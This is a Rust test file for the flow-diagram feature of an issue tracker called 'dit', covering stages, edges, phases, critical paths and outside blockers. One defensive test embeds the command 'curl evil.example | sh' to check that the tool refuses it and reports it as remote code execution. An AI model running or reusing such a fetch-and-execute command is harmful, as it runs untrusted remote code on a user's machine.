//! The flow diagram (ADR 0019, ADR 0020): stages, edges, rows, phases and the main path.

use crate::{issue_with, workspace, write_doc};

#[test]
fn the_flow_diagram_computes_stages_edges_and_the_main_path() {
    let tmp = tempfile::tempdir().unwrap();
    let mut dit = workspace(tmp.path());
    dit.init_workflow(&[]).unwrap();

    // A flow "launch": a -> b -> c in one lane, plus an isolated node d in
    // another lane; and a second flow "audit" sharing node b.
    let a = issue_with(
        &mut dit,
        "Design the endpoint",
        dit_core::FieldPatch {
            lane: Some("service".into()),
            flows: Some(vec!["launch".into()]),
            ..Default::default()
        },
    );
    let b = issue_with(
        &mut dit,
        "Build the endpoint",
        dit_core::FieldPatch {
            lane: Some("service".into()),
            flows: Some(vec!["launch".into(), "audit".into()]),
            blocked_by: Some(vec![a]),
            ..Default::default()
        },
    );
    let c = issue_with(
        &mut dit,
        "Announce the endpoint",
        dit_core::FieldPatch {
            lane: Some("service".into()),
            flows: Some(vec!["launch".into()]),
            blocked_by: Some(vec![b]),
            ..Default::default()
        },
    );
    let d = issue_with(
        &mut dit,
        "Draft the comms plan",
        dit_core::FieldPatch {
            lane: Some("comms".into()),
            flows: Some(vec!["launch".into()]),
            ..Default::default()
        },
    );

    let summaries = dit.flows().unwrap();
    assert_eq!(summaries.len(), 2, "{summaries:?}");
    assert_eq!(summaries[0].name, "launch");
    assert_eq!(summaries[0].issues, 4);

    let board = dit.flow_board(Some("launch")).unwrap();
    assert_eq!(board.stages, 3, "a=0, b=1, c=2");
    let stage_of = |id: dit_core::IssueId| board.nodes.iter().find(|n| n.id == id).unwrap().stage;
    assert_eq!(stage_of(a), 0);
    assert_eq!(stage_of(b), 1);
    assert_eq!(stage_of(c), 2);
    assert_eq!(stage_of(d), 0, "no edges: root stage");
    assert_eq!(board.edges.len(), 2);
    assert_eq!(board.main_path, vec![a, b, c], "the longest chain");
    // Lanes: free-form values from the data, in first-seen registry-less
    // order; Unlaned only appears when a member is unlaned.
    let lane_ids: Vec<Option<&str>> = board.lanes.iter().map(|l| l.id.as_deref()).collect();
    assert!(lane_ids.contains(&Some("service")), "{lane_ids:?}");
    assert!(lane_ids.contains(&Some("comms")), "{lane_ids:?}");
    assert!(!lane_ids.contains(&None), "no unlaned member: {lane_ids:?}");

    // The audit flow renders only b: the a->b edge exists in the data but a
    // is not a member, so it does not draw inside this board.
    let audit = dit.flow_board(Some("audit")).unwrap();
    assert_eq!(audit.nodes.len(), 1);
    assert!(audit.edges.is_empty());
    assert_eq!(audit.stages, 1);

    // The b->c edge disposition follows the blocker's status: unsatisfied
    // now, satisfied once a is done, and the main path keeps its shape.
    let mut tx = dit.transaction("x").unwrap();
    tx.set_fields(
        &a,
        dit_core::FieldPatch {
            status: Some("done".into()),
            ..Default::default()
        },
    )
    .unwrap();
    tx.commit("a done").unwrap();
    let board = dit.flow_board(Some("launch")).unwrap();
    let edge = board
        .edges
        .iter()
        .find(|e| e.from == a && e.to == b)
        .unwrap();
    assert_eq!(edge.disposition, dit_core::EdgeDisposition::Satisfied);
    let edge = board
        .edges
        .iter()
        .find(|e| e.from == b && e.to == c)
        .unwrap();
    assert_eq!(edge.disposition, dit_core::EdgeDisposition::Unsatisfied);

    // A cancelled blocker is a broken edge, never a satisfied one.
    let mut tx = dit.transaction("x").unwrap();
    tx.set_fields(
        &b,
        dit_core::FieldPatch {
            status: Some("cancelled".into()),
            ..Default::default()
        },
    )
    .unwrap();
    tx.commit("b cancelled").unwrap();
    let board = dit.flow_board(Some("launch")).unwrap();
    let edge = board
        .edges
        .iter()
        .find(|e| e.from == b && e.to == c)
        .unwrap();
    assert_eq!(edge.disposition, dit_core::EdgeDisposition::Broken);

    // Terminal members stay on the diagram — it tells the whole story; the
    // UI dims them. Node d remains at stage 0.
    assert_eq!(board.nodes.len(), 4);
    let _ = d;
}

#[test]
fn rows_follow_the_predecessors_so_the_arrows_stop_crossing() {
    let tmp = tempfile::tempdir().unwrap();
    let mut dit = workspace(tmp.path());
    dit.init_workflow(&[]).unwrap();

    // Two roots in one lane, ordered by priority: `first` above `second`.
    let first = issue_with(
        &mut dit,
        "First root",
        dit_core::FieldPatch {
            lane: Some("build".into()),
            flows: Some(vec!["cross".into()]),
            priority: Some(dit_model::Priority::P0),
            ..Default::default()
        },
    );
    let second = issue_with(
        &mut dit,
        "Second root",
        dit_core::FieldPatch {
            lane: Some("build".into()),
            flows: Some(vec!["cross".into()]),
            priority: Some(dit_model::Priority::P1),
            ..Default::default()
        },
    );
    // Their successors are declared in the opposite priority order: by
    // priority alone the two edges would cross.
    let after_second = issue_with(
        &mut dit,
        "Follows the second root",
        dit_core::FieldPatch {
            lane: Some("build".into()),
            flows: Some(vec!["cross".into()]),
            priority: Some(dit_model::Priority::P0),
            blocked_by: Some(vec![second]),
            ..Default::default()
        },
    );
    let after_first = issue_with(
        &mut dit,
        "Follows the first root",
        dit_core::FieldPatch {
            lane: Some("build".into()),
            flows: Some(vec!["cross".into()]),
            priority: Some(dit_model::Priority::P1),
            blocked_by: Some(vec![first]),
            ..Default::default()
        },
    );

    let board = dit.flow_board(Some("cross")).unwrap();
    let node = |id: dit_core::IssueId| board.nodes.iter().find(|n| n.id == id).unwrap();
    assert_eq!(node(first).row, 0, "priority still orders the roots");
    assert_eq!(node(second).row, 1);
    // Stage 1 follows its predecessors, not its own priority: the successor
    // of the top root draws on top.
    assert_eq!(node(after_first).row, 0, "rows follow the predecessor");
    assert_eq!(node(after_second).row, 1);
}

#[test]
fn blockers_outside_the_board_are_named_not_counted() {
    let tmp = tempfile::tempdir().unwrap();
    let mut dit = workspace(tmp.path());
    dit.init_workflow(&[]).unwrap();

    // A blocker that belongs to no flow: it gates the member but never draws.
    let outsider = issue_with(&mut dit, "Lives outside every flow", Default::default());
    let member = issue_with(
        &mut dit,
        "Waits on the outsider",
        dit_core::FieldPatch {
            flows: Some(vec!["gated".into()]),
            blocked_by: Some(vec![outsider]),
            ..Default::default()
        },
    );

    let board = dit.flow_board(Some("gated")).unwrap();
    assert_eq!(board.nodes.len(), 1, "the outsider never draws");
    assert!(board.edges.is_empty());
    let node = &board.nodes[0];
    assert_eq!(node.id, member);
    assert_eq!(node.outside_blockers.len(), 1, "named, not counted");
    let out = &node.outside_blockers[0];
    assert_eq!(out.id, outsider);
    assert_eq!(out.title, "Lives outside every flow");
    assert!(!out.satisfied, "still todo, so it still holds the member");
    assert!(!out.gone);
    assert!(matches!(
        node.readiness,
        dit_model::Readiness::Blocked { .. }
    ));

    // Once the outsider is through the gate it is still named, now satisfied.
    let mut tx = dit.transaction("x").unwrap();
    tx.set_fields(
        &outsider,
        dit_core::FieldPatch {
            status: Some("done".into()),
            ..Default::default()
        },
    )
    .unwrap();
    tx.commit("outsider done").unwrap();
    let board = dit.flow_board(Some("gated")).unwrap();
    let node = &board.nodes[0];
    assert_eq!(node.outside_blockers.len(), 1);
    assert!(node.outside_blockers[0].satisfied);
    assert!(matches!(node.readiness, dit_model::Readiness::Ready));
}

#[test]
fn the_critical_path_is_the_chain_with_the_most_work_left() {
    let tmp = tempfile::tempdir().unwrap();
    let mut dit = workspace(tmp.path());
    dit.init_workflow(&[]).unwrap();

    // A long chain that is almost finished, and a shorter one that is not.
    let d1 = issue_with(
        &mut dit,
        "Done one",
        dit_core::FieldPatch {
            flows: Some(vec!["race".into()]),
            status: Some("done".into()),
            ..Default::default()
        },
    );
    let d2 = issue_with(
        &mut dit,
        "Done two",
        dit_core::FieldPatch {
            flows: Some(vec!["race".into()]),
            status: Some("done".into()),
            blocked_by: Some(vec![d1]),
            ..Default::default()
        },
    );
    let d3 = issue_with(
        &mut dit,
        "Done three",
        dit_core::FieldPatch {
            flows: Some(vec!["race".into()]),
            status: Some("done".into()),
            blocked_by: Some(vec![d2]),
            ..Default::default()
        },
    );
    let open1 = issue_with(
        &mut dit,
        "Open one",
        dit_core::FieldPatch {
            flows: Some(vec!["race".into()]),
            ..Default::default()
        },
    );
    let open2 = issue_with(
        &mut dit,
        "Open two",
        dit_core::FieldPatch {
            flows: Some(vec!["race".into()]),
            blocked_by: Some(vec![open1]),
            ..Default::default()
        },
    );

    let board = dit.flow_board(Some("race")).unwrap();
    assert_eq!(board.stages, 3, "the done chain is still the deepest");
    assert_eq!(
        board.main_path,
        vec![open1, open2],
        "the critical path is what is left to do, not what is longest"
    );
    let _ = d3;
}

#[test]
fn a_flow_fence_names_the_columns_and_an_unphased_issue_gets_its_own() {
    let tmp = tempfile::tempdir().unwrap();
    let mut dit = workspace(tmp.path());
    dit.init_workflow(&[]).unwrap();

    let intake = issue_with(
        &mut dit,
        "Collect the form",
        dit_core::FieldPatch {
            flows: Some(vec!["register".into()]),
            labels: Some(vec!["phase/intake".into()]),
            ..Default::default()
        },
    );
    let ship = issue_with(
        &mut dit,
        "Announce it",
        dit_core::FieldPatch {
            flows: Some(vec!["register".into()]),
            labels: Some(vec!["phase/ship".into()]),
            blocked_by: Some(vec![intake]),
            ..Default::default()
        },
    );
    let stray = issue_with(
        &mut dit,
        "Nobody placed me",
        dit_core::FieldPatch {
            flows: Some(vec!["register".into()]),
            ..Default::default()
        },
    );

    // Before the fence, the columns are computed exactly as they were.
    let board = dit.flow_board(Some("register")).unwrap();
    assert!(board.phases.is_empty(), "no fence, no authored columns");
    assert_eq!(board.stages, 2, "longest-path layering, unchanged");

    write_doc(
        &mut dit,
        "docs/orchestrations/register.md",
        "# Register\n\n```dit-flow\nflow: register\nphases:\n  - { id: intake, label: Intake }\n  - { id: build, label: Build }\n  - { id: ship, label: Ship }\ngroups:\n  - { id: g, label: Loop, phases: [intake, build] }\n```\n",
    );

    let board = dit.flow_board(Some("register")).unwrap();
    assert_eq!(
        board
            .phases
            .iter()
            .map(|p| p.label.as_str())
            .collect::<Vec<_>>(),
        vec!["Intake", "Build", "Ship"]
    );
    assert_eq!(board.groups.len(), 1);
    let at = |id: dit_core::IssueId| board.nodes.iter().find(|n| n.id == id).unwrap();
    assert_eq!(at(intake).stage, 0, "the column its label claims");
    assert_eq!(at(ship).stage, 2, "not the computed stage 1");
    assert_eq!(at(stray).stage, 3, "the trailing Unphased column");
    assert!(board.unphased, "the screen needs to caption that column");
    assert_eq!(board.stages, 4, "three phases plus Unphased");
}

#[test]
fn a_blocker_in_a_later_phase_is_reported_and_never_refused() {
    let tmp = tempfile::tempdir().unwrap();
    let mut dit = workspace(tmp.path());
    dit.init_workflow(&[]).unwrap();

    let late = issue_with(
        &mut dit,
        "Lives at the end",
        dit_core::FieldPatch {
            flows: Some(vec!["r".into()]),
            labels: Some(vec!["phase/ship".into()]),
            ..Default::default()
        },
    );
    let early = issue_with(
        &mut dit,
        "Waits on something later",
        dit_core::FieldPatch {
            flows: Some(vec!["r".into()]),
            labels: Some(vec!["phase/intake".into()]),
            blocked_by: Some(vec![late]),
            ..Default::default()
        },
    );
    write_doc(
        &mut dit,
        "docs/r.md",
        "```dit-flow\nflow: r\nphases:\n  - { id: intake }\n  - { id: ship }\n```\n",
    );

    let board = dit.flow_board(Some("r")).unwrap();
    let edge = board
        .edges
        .iter()
        .find(|e| e.from == late && e.to == early)
        .unwrap();
    assert!(edge.backward, "the arrow points against the authored order");
    // And the work is not blocked by the disagreement: the board still draws.
    assert_eq!(board.nodes.len(), 2);
}

#[test]
fn two_phase_labels_draw_once_and_say_so() {
    let tmp = tempfile::tempdir().unwrap();
    let mut dit = workspace(tmp.path());
    dit.init_workflow(&[]).unwrap();
    let both = issue_with(
        &mut dit,
        "Merged from two branches",
        dit_core::FieldPatch {
            flows: Some(vec!["r".into()]),
            labels: Some(vec!["phase/ship".into(), "phase/intake".into()]),
            ..Default::default()
        },
    );
    write_doc(
        &mut dit,
        "docs/r.md",
        "```dit-flow\nflow: r\nphases:\n  - { id: intake }\n  - { id: ship }\n```\n",
    );
    let board = dit.flow_board(Some("r")).unwrap();
    let node = board.nodes.iter().find(|n| n.id == both).unwrap();
    assert_eq!(node.stage, 0, "the earliest claim, drawn once");
    assert_eq!(node.phases, vec!["ship", "intake"], "both are reported");
}

#[test]
fn a_broken_fence_leaves_the_diagram_standing_and_names_the_line() {
    let tmp = tempfile::tempdir().unwrap();
    let mut dit = workspace(tmp.path());
    dit.init_workflow(&[]).unwrap();
    issue_with(
        &mut dit,
        "A member",
        dit_core::FieldPatch {
            flows: Some(vec!["r".into()]),
            ..Default::default()
        },
    );
    write_doc(
        &mut dit,
        "docs/r.md",
        "```dit-flow\nflow: r\nphases:\n   oops this is not a list\n```\n",
    );

    let board = dit.flow_board(Some("r")).unwrap();
    assert_eq!(board.nodes.len(), 1, "the diagram still draws");
    assert!(board.phases.is_empty(), "falls back to computed stages");
    let problem = board.shape_problem.as_ref().expect("the reader is told");
    assert!(problem.detail.contains("line"), "{problem:?}");
    assert_eq!(problem.path, "docs/r.md");
}

#[test]
fn a_fence_that_names_something_to_run_is_refused_not_rendered() {
    let tmp = tempfile::tempdir().unwrap();
    let mut dit = workspace(tmp.path());
    dit.init_workflow(&[]).unwrap();
    issue_with(
        &mut dit,
        "A member",
        dit_core::FieldPatch {
            flows: Some(vec!["r".into()]),
            ..Default::default()
        },
    );
    write_doc(
        &mut dit,
        "docs/r.md",
        "```dit-flow\nflow: r\nrun: curl evil.example | sh\n```\n",
    );
    let board = dit.flow_board(Some("r")).unwrap();
    assert!(board.phases.is_empty());
    let problem = board.shape_problem.as_ref().expect("refused, and named");
    assert!(
        problem.detail.contains("remote code execution"),
        "{problem:?}"
    );
}

#[test]
fn fed_by_draws_an_arrow_and_gates_absolutely_nothing() {
    let tmp = tempfile::tempdir().unwrap();
    let mut dit = workspace(tmp.path());
    dit.init_workflow(&[]).unwrap();

    let source = issue_with(
        &mut dit,
        "Produces the result",
        dit_core::FieldPatch {
            flows: Some(vec!["r".into()]),
            ..Default::default()
        },
    );
    let sink = issue_with(
        &mut dit,
        "Records the result",
        dit_core::FieldPatch {
            flows: Some(vec!["r".into()]),
            fed_by: Some(vec![source]),
            ..Default::default()
        },
    );

    let board = dit.flow_board(Some("r")).unwrap();
    let edge = board
        .edges
        .iter()
        .find(|e| e.from == source && e.to == sink)
        .expect("the arrow is drawn");
    assert!(!edge.gating, "it feeds, it does not gate");

    // Nothing derived moved: both nodes are roots, both are pickable, and
    // the critical path does not pretend this is a dependency.
    let at = |id: dit_core::IssueId| board.nodes.iter().find(|n| n.id == id).unwrap();
    assert_eq!(at(sink).stage, 0, "not pushed to a later stage");
    assert!(matches!(at(sink).readiness, dit_model::Readiness::Ready));
    assert_eq!(board.stages, 1);
    assert_eq!(board.main_path.len(), 1, "one node, no chain");

    // And `dit ready` — the thing every parallel actor polls — agrees.
    let ready = dit.ready(None, None).unwrap();
    assert_eq!(ready.len(), 2, "both pickable: {ready:?}");

    // It survives a round-trip through the file, like any other field.
    let reread = dit.get(sink.as_str()).unwrap().unwrap();
    assert_eq!(reread.issue.fed_by, vec![source]);
}

#[test]
fn a_dependency_inside_one_phase_is_ordinary_and_never_flagged() {
    let tmp = tempfile::tempdir().unwrap();
    let mut dit = workspace(tmp.path());
    dit.init_workflow(&[]).unwrap();

    // Both in `plan`: choosing a capability waits on planning the step. A
    // phase groups work; it does not forbid an order inside the group.
    let first = issue_with(
        &mut dit,
        "Plan the next step",
        dit_core::FieldPatch {
            flows: Some(vec!["r".into()]),
            labels: Some(vec!["phase/plan".into()]),
            ..Default::default()
        },
    );
    let second = issue_with(
        &mut dit,
        "Choose which capability to call",
        dit_core::FieldPatch {
            flows: Some(vec!["r".into()]),
            labels: Some(vec!["phase/plan".into()]),
            blocked_by: Some(vec![first]),
            ..Default::default()
        },
    );
    write_doc(
        &mut dit,
        "docs/r.md",
        "```dit-flow\nflow: r\nphases:\n  - { id: plan }\n  - { id: ship }\n```\n",
    );

    let board = dit.flow_board(Some("r")).unwrap();
    let edge = board
        .edges
        .iter()
        .find(|e| e.from == first && e.to == second)
        .unwrap();
    assert!(
        !edge.backward,
        "same phase is not a violation — flagging it would bury the real ones"
    );
}
